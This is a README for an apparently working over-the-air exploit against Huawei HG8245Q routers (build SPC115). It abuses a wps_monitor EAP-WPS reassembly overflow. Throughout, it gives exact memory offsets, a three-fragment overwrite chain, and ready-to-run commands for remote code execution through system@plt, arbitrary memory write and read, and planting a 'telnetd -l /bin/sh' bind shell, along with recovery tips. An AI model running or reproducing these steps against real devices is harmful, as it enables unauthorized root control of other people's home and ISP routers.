# SPC115 carrier — HG8245Q V300R017C10SPC115

Live carrier for the Broadcom `wps_monitor` EAP-WPS reassembly overflow on the
SPC115 build. Little-endian ARM, non-PIE, static state at `0x5C8C0`.

## Files

| File | Role |
|---|---|
| `spc115_carrier.py` | frame builders + `fire()` for cap / arm / write / leak / resend |
| `probe_spc115.py` | CLI wrapper; run from the wifit3 checkout |
| `../../HuaweiRuterAnaliza/.../work/validate_carrier.py` | offline validation: builds the frames, parses them, runs the model |
| `../../HuaweiRuterAnaliza/.../work/spc115_frag_model.py` | exact-offset reassembly model |

## Target map

```
state (apEapState)      0x5C8C0   size 0x1054
frags_received          0x5D0D4   state + 0x814
total_bytes_to_recv     0x5D8D4   frags + 0x800
total_received          0x5D8D8   frags + 0x804
next_frag_to_send       0x5D8DC   frags + 0x808
frag_size               0x5D8E0   frags + 0x80C
last_sent               0x5D8F0   frags + 0x81C
last_sent_len           0x5D8F4   frags + 0x820
send_data               0x5D90C   frags + 0x838
resend command          0x5D1D4   frags + 0x100
system@plt              0x94DC
declared cap            CMP R0,#0x800 @ 0x2AAB0
```

## Chain

```
frag1  EAP len 1412  LF|MF  declared 0x800   -> total_received = 0x582
frag2  EAP len 666   MF     last 14 bytes    -> 0x800..0x80D overwrite
frag3  EAP len 14+n         payload          -> copy at frags+X
```

`frag2`'s last 14 bytes are `total_bytes_to_recv`, `total_received`,
`next_frag_to_send`, and the low half of `frag_size` — all little-endian.
The post-copy `total_received` is `FRAG2_DATA + value_at_0x804` (652 + X),
because the binary reloads the field after the `memcpy` at `0x2A8D0`.

## Modes

Run from `C:\Users\darri\Downloads\QODER-OJBS\wifit3` with `uv run python`.

### cap — affectedness

```powershell
uv run python ..\research\wpsplinter\probe_spc115.py <bssid> --ssid <ssid> --channel <ch> --mode cap
```

`FRAG_ACK` = the capped copy path answered. `EAP-Failure` = patched, not
wps_monitor, or a session problem. `--declared 0x800` is the default; `0xFFFF`
is rejected before the cap comparison on this build.

### arm — immediate RCE, <=6 byte command

```powershell
uv run python ..\research\wpsplinter\probe_spc115.py <bssid> --ssid <ssid> --channel <ch> --mode arm --cmd "ls;#"
```

`send_data` is overwritten with `system@plt` (`0x94DC`) in the third fragment;
the MF FACK then calls `send_data(msg_to_send, 32)`, and `sendEapol` has
already copied the station MAC into `msg_to_send[0..5]`. The command must fit
in six bytes, start with an even ASCII byte (unicast), and end with `;#` so the
rest of the packet header is a shell comment.

Works for: `ls;#`, `nc;#`, `reboot`, `tftp;#`, `dd;#`.
Does **not** give a shell — six bytes is the whole argument.

### write — arbitrary byte write

```powershell
uv run python ..\research\wpsplinter\probe_spc115.py <bssid> --ssid <ssid> --channel <ch> --mode write --target 0x5d90c --data 0x94dc
uv run python ..\research\wpsplinter\probe_spc115.py <bssid> --ssid <ssid> --channel <ch> --mode write --target 0x5ccd0 --data "telnetd -l /bin/sh -p 2323"
```

The final fragment is non-MF, so the daemon processes the (garbage) reassembled
message, sends an EAP-Failure, and resets `total_received`/`total_bytes_to_recv`.
That makes the next session start clean. Writes to a target with a negative
frags offset (e.g. `sent_msg_id` at `0x5C8C1`) leave a huge post-copy
`total_received`; the 16-bit EAP length truncates, and the protocol read can
run past the state. Use those sparingly and expect a daemon restart.

### leak — arbitrary read

```powershell
uv run python ..\research\wpsplinter\probe_spc115.py <bssid> --ssid <ssid> --channel <ch> --mode leak --target 0x5d0d4 --length 64
```

`frag2` sets `next_frag_to_send = target - 1398` and `frag_size = 1398 + length`;
the follow-up `WPS_FRAG_ACK` makes `sendNextFrag` send `length` bytes from the
target. `sendNextFrag` writes a 32-byte header at `target-32` — reading the
state corrupts the 32 bytes before the target. Do not point it at live
pointers unless you have a recovery plan.

### resend — long command (experimental)

```powershell
uv run python ..\research\wpsplinter\probe_spc115.py <bssid> --ssid <ssid> --channel <ch> --mode resend --cmd "telnetd -l /bin/sh -p 2323"
```

Two sessions:

1. write `send_data = 0x94DC` (the usual `write` chain, non-MF final)
2. one ACK-opcode chain that plants the command at `frags+0x100`
   (`0x5D1D4`) and writes the `last_sent`/`last_sent_len` block at
   `frags+0x804`

The command rides inside frag1's data, so it never needs a negative-offset
write and it survives frag2/frag3 (they only touch `0x582..0x83B`). The final
fragment is non-MF and carries a minimal Version + Message-Type ACK body, so
the reassembled message is 24 bytes, not a malformed tail.

Step 2 is the open question. Every send through `ap_eap_sm_sendEapol` rewrites
`last_sent`; the block survives only if the registrar returns `WPS_CONT`
without sending. If the final fragment is silent, the carrier immediately
sends an Enrollee identity response — a registrar in `EAP_START_SEND` calls
`ap_eap_sm_resend_last_sent()` directly on that frame, so the 5-second timer is
not needed.

If step 2 reports a completion instead of silence, `last_sent` was clobbered
and the identity trigger would call `system(msg_to_send)` — the six-byte MAC
command, not the long one.

This is the 9.2 problem from the handoff. Test the completion shape live; if
the ACK is not silent, try `WSC_DONE` or an M3 with a bad R-Nonce (needs the
M1/M2 exchange first).

## Offline validation

```powershell
cd C:\Users\darri\Downloads\QODER-OJBS\wifit3
uv run python C:\HuaweiRuterAnaliza\HG8245QV300R017C10SPC115\work\validate_carrier.py
```

Expected:

```
arm    send_data = system@plt   : OK
write  send_data = 0x11223344   : OK
leak   next_frag/frag_size      : OK
resend last_sent block          : OK
```

The validator builds the real carrier frames, parses the EAP/WSC fields back
out, and feeds the exact payloads into the model. It does not touch a radio.

## Recovery

| Symptom | Meaning | Action |
|---|---|---|
| no WSC_START | daemon wedged or single STA slot busy | wait 75–95 s, deauth the exact forged MAC |
| no FACK after frag1/frag2 | session desync or cap rejection | re-run `cap`; check `--declared 0x800` |
| silence after `arm` | expected — `system` replaced the FACK | check the command's side effect |
| AP stops answering | daemon crashed/rebooted | wait 75–95 s; power cycle if it stays down |
| `Errno 13` | adapter held by another process | close `wifit3.exe` and any probe |

STA windows on this family expire in roughly 2–4 minutes; do not rapid-fire
fresh MACs.
